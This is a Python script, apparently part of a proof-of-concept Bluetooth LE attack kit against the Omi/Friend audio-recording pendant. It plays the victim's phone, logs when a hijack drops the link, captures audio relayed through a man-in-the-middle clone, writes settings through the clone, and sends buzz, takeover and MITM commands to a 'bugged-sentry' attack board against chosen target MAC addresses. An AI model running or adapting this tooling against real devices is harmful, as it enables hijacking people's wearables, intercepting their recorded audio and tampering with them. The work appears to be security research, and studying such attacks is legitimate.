#!/usr/bin/env python3
"""
Victim central on the Mac's own Bluetooth (via bleak / CoreBluetooth), so the
attack can be driven and observed end to end from one machine: this holds a real
connection to the pendant exactly like the phone/browser would, and logs the
moment it drops -- which is the disruption when the XIAO hijacks the link.

  scan                 find the Omi and print its CoreBluetooth id
  hold   [--secs N]    connect once and hold, logging connect/disconnect
  loop   [--secs N]    connect/hold/disconnect repeatedly (feeds the attacker
                       a stream of CONNECT_INDs to catch)
"""
import asyncio, sys, time, argparse
from bleak import BleakScanner, BleakClient

OMI_SERVICE = "19b10000-e8f2-537e-4f6c-d104768a1214"
NAME_MARKERS = ("omi", "friend")

def omi(short): return f"19b1{short}-e8f2-537e-4f6c-d104768a1214"
READABLE = {"micGain": omi("0012"), "ledDim": omi("0011"), "mute": omi("0013"), "devName": omi("0014")}
AUDIO_DATA = omi("0001")
AUDIO_CODEC = omi("0002")


TARGET_NAME = None  # set from --name for an exact-name match (disambiguates the impersonator)

async def find_omi(timeout=8.0):
    tgt = TARGET_NAME.lower() if TARGET_NAME else None
    print(f"[victim] scanning (Mac BT) {'for name '+repr(TARGET_NAME) if tgt else 'for the Omi'} for {timeout:.0f}s ...")
    devs = await BleakScanner.discover(timeout=timeout, return_adv=True)
    for d, adv in devs.values():
        name = (adv.local_name or d.name or "").lower()
        uuids = [u.lower() for u in (adv.service_uuids or [])]
        if tgt is not None:
            match = (name == tgt)
        else:
            match = any(m in name for m in NAME_MARKERS) or OMI_SERVICE in uuids
        if match:
            print(f"[victim] found: {d.address}  name={adv.local_name!r}  rssi={adv.rssi}")
            return d
    print("[victim] target not found (advertising + in range?)")
    return None


async def cmd_scan(args):
    await find_omi(args.scan_secs)


async def connect_and_hold(dev, secs):
    t_connect = time.time()
    state = {"intentional": False, "dropped_early": False}
    dropped = asyncio.Event()

    def on_disc(_):
        dt = time.time() - t_connect
        if state["intentional"]:
            return  # our own context exit, not an attack
        state["dropped_early"] = True
        print(f"[victim] *** LINK DROPPED by something external after {dt:.1f}s "
              f"-- THIS IS THE DISRUPTION ***")
        dropped.set()

    try:
        async with BleakClient(dev, disconnected_callback=on_disc, timeout=20.0) as client:
            print(f"[victim] CONNECTED to {dev.address} (holding {secs:.0f}s)")
            try:
                print(f"[victim] discovered {len(list(client.services))} services")
            except Exception as e:
                print("[victim] service discovery note:", e)
            t_end = time.time() + secs
            while time.time() < t_end and not dropped.is_set():
                await asyncio.sleep(0.3)
            if not dropped.is_set():
                state["intentional"] = True  # we are about to disconnect on purpose
                print(f"[victim] held the full {secs:.0f}s, no disruption; releasing")
    except Exception as e:
        if not state["intentional"] and not state["dropped_early"]:
            print(f"[victim] connect/hold error (possible disruption): {e}")
            state["dropped_early"] = True
    return state["dropped_early"]


async def cmd_hold(args):
    dev = await find_omi(args.scan_secs)
    if dev:
        await connect_and_hold(dev, args.secs)


async def cmd_loop(args):
    deadline = time.time() + args.timeout
    rounds = 0
    while time.time() < deadline:
        rounds += 1
        print(f"\n[victim] --- round {rounds} ---")
        dev = await find_omi(args.scan_secs)
        if dev is None:
            await asyncio.sleep(1.0)
            continue
        disrupted = await connect_and_hold(dev, args.secs)
        if disrupted and args.stop_on_disrupt:
            print("[victim] stopping: link was disrupted.")
            return
        await asyncio.sleep(args.gap)
    print("[victim] loop window ended.")


async def cmd_read(args):
    dev = await find_omi(args.scan_secs)
    if dev is None:
        return
    try:
        async with BleakClient(dev, timeout=20.0) as client:
            print(f"[victim] CONNECTED to {dev.address}; reading settings the attacker may have changed:")
            for label, uuid in READABLE.items():
                try:
                    val = await client.read_gatt_char(uuid)
                    print(f"[victim]   {label:8} ({uuid}) = 0x{bytes(val).hex()}")
                except Exception as e:
                    print(f"[victim]   {label:8} not readable: {e}")
    except Exception as e:
        print(f"[victim] read error: {e}")


async def cmd_capture(args):
    """Connect as the app would, read the codec, subscribe to audio, and
    reassemble the Omi-framed notifications into codec frames."""
    dev = await find_omi(args.scan_secs)
    if dev is None:
        return
    frames = []           # completed codec (Opus) packets
    cur = bytearray()
    notif_count = 0

    def on_audio(_char, data):
        nonlocal cur, notif_count
        notif_count += 1
        if len(data) <= 3:
            return
        index, payload = data[2], bytes(data[3:])
        if index == 0:
            if cur:
                frames.append(bytes(cur))
            cur = bytearray(payload)
        else:
            cur.extend(payload)

    audio_uuid = getattr(args, "audio_uuid", None) or AUDIO_DATA
    codec_uuid = getattr(args, "codec_uuid", None) or AUDIO_CODEC
    try:
        async with BleakClient(dev, timeout=20.0) as client:
            print(f"[victim] CONNECTED to {dev.address}")
            try:
                codec = await client.read_gatt_char(codec_uuid)
                print(f"[victim] codec = {list(codec)} (21 = Opus 16kHz)")
            except Exception as e:
                print("[victim] codec read note:", e)
            await client.start_notify(audio_uuid, on_audio)
            print(f"[victim] subscribed to {audio_uuid}; capturing {args.secs:.0f}s ...")
            await asyncio.sleep(args.secs)
            await client.stop_notify(audio_uuid)
            if cur:
                frames.append(bytes(cur))
    except Exception as e:
        print(f"[victim] capture error: {e}")

    print(f"[victim] received {notif_count} notifications -> {len(frames)} reassembled frames")
    if frames:
        for marker in (b"VICTORY-FRAME", b"FIELDY-LIVE-MITM"):
            hit = sum(1 for f in frames if marker in f)
            if hit:
                print(f"[victim] *** {hit} frames carry the marker {marker.decode()!r} -> relayed through the MITM ***")
        # save raw frames length-prefixed for later decode
        out = bytearray()
        for f in frames:
            out.append(min(len(f), 255)); out += f[:255]
        path = "/Users/cns/httpdocs/bugged-out/takeover-poc/captured.frames.bin"
        open(path, "wb").write(out)
        print(f"[victim] saved frames to {path}")



WRITABLE = {"micGain": omi("0012"), "ledDim": omi("0011"), "mute": omi("0013")}

async def cmd_poke(args):
    """Write a setting THROUGH the clone. The board's mirror_write forwards it to
    the real device; watch the board log for 'write-forward VERIFIED' to confirm
    the real device honoured it (the clone's own read-back is the cached value)."""
    dev = await find_omi(args.scan_secs)
    if dev is None:
        return
    uuid = WRITABLE.get(args.char, args.char)
    data = bytes.fromhex(args.value)
    try:
        async with BleakClient(dev, timeout=20.0) as client:
            print(f"[victim] CONNECTED to {dev.address}; writing {args.char}=0x{data.hex()} via the clone")
            await client.write_gatt_char(uuid, data, response=True)
            print(f"[victim] wrote {len(data)} byte(s) to {uuid} (forwarded to the real device by the MITM)")
            try:
                rb = await client.read_gatt_char(uuid)
                print(f"[victim] clone read-back {args.char} = 0x{bytes(rb).hex()} (cached at connect; board log has the live value)")
            except Exception as e:
                print(f"[victim] clone read-back note: {e}")
    except Exception as e:
        print(f"[victim] poke error: {e}")


SENTRY_SVC = "b0dd1e55-0001-4b7a-9c3e-0f1a2b3c4d5e"
SENTRY_DET = "b0dd1e55-0002-4b7a-9c3e-0f1a2b3c4d5e"
SENTRY_CMD = "b0dd1e55-0003-4b7a-9c3e-0f1a2b3c4d5e"

async def cmd_sentry(args):
    """Exercise the bugged-sentry board exactly as the Web Bluetooth page does:
    connect, subscribe to detections, then write a buzz/takeover command for a
    chosen in-scope target. Proves the firmware command path independent of the
    browser."""
    import json as _json
    print(f"[victim] scanning for 'bugged-sentry' {args.scan_secs:.0f}s ...")
    devs = await BleakScanner.discover(timeout=args.scan_secs, return_adv=True)
    dev = None
    for d, adv in devs.values():
        nm = (adv.local_name or d.name or "")
        if nm == "bugged-sentry" or SENTRY_SVC in [u.lower() for u in (adv.service_uuids or [])]:
            dev = d; print(f"[victim] found sentry {d.address} rssi={adv.rssi}"); break
    if dev is None:
        print("[victim] bugged-sentry not found (advertising?)"); return
    seen = []
    def on_det(_c, data):
        try:
            r = _json.loads(bytes(data).decode()); seen.append(r)
            print(f"[victim] detection: {r}")
        except Exception as e:
            print("[victim] det parse note:", e)
    try:
        async with BleakClient(dev, timeout=20.0) as client:
            print(f"[victim] CONNECTED to sentry {dev.address}; subscribing to detections")
            await client.start_notify(SENTRY_DET, on_det)
            await asyncio.sleep(args.secs)
            if getattr(args, "action", "buzz") == "release":
                print("[victim] writing RELEASE")
                await client.write_gatt_char(SENTRY_CMD, bytes([0x04]), response=True)
                await asyncio.sleep(3); return
            target = args.target
            if not target:
                inscope = [d for d in seen if str(d.get("scope", "")).startswith("in-scope")]
                if inscope:
                    target = inscope[-1]["addr"]
            if not target:
                print("[victim] no in-scope target to buzz; pass --target <MAC>"); return
            import re as _re
            m = _re.search(r"([0-9A-Fa-f]{2}(:[0-9A-Fa-f]{2}){5})", target)
            octets = [int(x, 16) for x in m.group(1).split(":")]
            le = bytes(reversed(octets))
            typ = 0 if "public" in target.lower() else 1   # wearables use random addrs
            op = {"buzz":0x01,"takeover":0x03,"mitm":0x05}.get(getattr(args,"action","buzz"),0x01)
            cmd = bytes([op, typ]) + le
            if getattr(args,"action","buzz")=="release":
                cmd=bytes([0x04]); print("[victim] writing RELEASE")
            else:
                print(f"[victim] writing {args.action.upper()} for {target} -> {cmd.hex()}")
            await client.write_gatt_char(SENTRY_CMD, cmd, response=True)
            print("[victim] command written; watch the board log for occupy+buzz")
            await asyncio.sleep(5)
            then = getattr(args, "then", None)
            if then:
                await asyncio.sleep(getattr(args, "then_after", 5.0))
                if not client.is_connected:
                    print("[victim] control connection DROPPED before --then (lost control)"); return
                if then == "release":
                    tcmd = bytes([0x04]); print("[victim] (same held connection) RELEASE during MITM")
                else:
                    top = {"buzz":0x01,"takeover":0x03,"mitm":0x05}.get(then,0x01)
                    tcmd = bytes([top, typ]) + le; print(f"[victim] (same held connection) {then.upper()} during MITM")
                await client.write_gatt_char(SENTRY_CMD, tcmd, response=True)
                print("[victim] 2nd command written on the still-open control link")
                await asyncio.sleep(3)
    except Exception as e:
        print(f"[victim] sentry error: {e}")


async def cmd_scanall(args):
    print(f"[victim] broad scan {args.scan_secs:.0f}s (all named devices) ...")
    devs = await BleakScanner.discover(timeout=args.scan_secs, return_adv=True)
    for d, adv in sorted(devs.values(), key=lambda x: -(x[1].rssi or -999)):
        nm = adv.local_name or d.name
        if nm or (adv.service_uuids and any("19b10000" in u.lower() for u in adv.service_uuids)):
            print(f"[victim]   {d.address}  name={nm!r}  rssi={adv.rssi}  svc={adv.service_uuids}")
    print("[victim] scan done")



async def cmd_services(args):
    dev = await find_omi(args.scan_secs)
    if dev is None: return
    async with BleakClient(dev, timeout=20.0) as client:
        print(f"[victim] CONNECTED to {dev.address}; discovering GATT ...")
        nsvc=0; nchar=0
        for svc in client.services:
            nsvc+=1
            print(f"[victim]   svc {svc.uuid}")
            for ch in svc.characteristics:
                nchar+=1
                print(f"[victim]      char {ch.uuid}  props={','.join(ch.properties)}")
        print(f"[victim] total: {nsvc} services, {nchar} characteristics")

def main():
    p = argparse.ArgumentParser(description=__doc__)
    p.add_argument("--scan-secs", type=float, default=8.0)
    p.add_argument("--name", default=None, help="exact advertised name to target (e.g. the impersonator)")
    sub = p.add_subparsers(dest="cmd", required=True)
    s = sub.add_parser("scan"); s.set_defaults(fn=cmd_scan)
    s = sub.add_parser("read"); s.set_defaults(fn=cmd_read)
    s = sub.add_parser("scanall"); s.set_defaults(fn=cmd_scanall)
    s = sub.add_parser("services"); s.set_defaults(fn=cmd_services)
    s = sub.add_parser("poke")
    s.add_argument("--char", default="ledDim", help="micGain|ledDim|mute or a full UUID")
    s.add_argument("--value", default="10", help="hex byte(s) to write, e.g. 10")
    s.set_defaults(fn=cmd_poke)
    s = sub.add_parser("sentry")
    s.add_argument("--secs", type=float, default=8.0, help="collect detections for N s before buzzing")
    s.add_argument("--target", default=None, help="target MAC (default: last in-scope detection)")
    s.add_argument("--action", default="buzz", choices=["buzz","takeover","mitm","release"])
    s.add_argument("--then", default=None, choices=["buzz","takeover","mitm","release"],
                   help="a 2nd command on the SAME held connection (proves control is kept mid-MITM)")
    s.add_argument("--then-after", dest="then_after", type=float, default=5.0,
                   help="seconds to hold before the --then command")
    s.set_defaults(fn=cmd_sentry)
    s = sub.add_parser("capture"); s.add_argument("--secs", type=float, default=15.0)
    s.add_argument("--audio-uuid", dest="audio_uuid", default=None, help="audio notify char UUID (default = Omi 19b10001)")
    s.add_argument("--codec-uuid", dest="codec_uuid", default=None, help="codec read char UUID (default = Omi 19b10002)")
    s.set_defaults(fn=cmd_capture)
    s = sub.add_parser("hold"); s.add_argument("--secs", type=float, default=60.0); s.set_defaults(fn=cmd_hold)
    s = sub.add_parser("loop")
    s.add_argument("--secs", type=float, default=4.0, help="hold time per round")
    s.add_argument("--gap", type=float, default=1.0, help="gap between rounds")
    s.add_argument("--timeout", type=float, default=120.0)
    s.add_argument("--stop-on-disrupt", action="store_true")
    s.set_defaults(fn=cmd_loop)
    args = p.parse_args()
    global TARGET_NAME
    TARGET_NAME = args.name
    asyncio.run(args.fn(args))


if __name__ == "__main__":
    main()
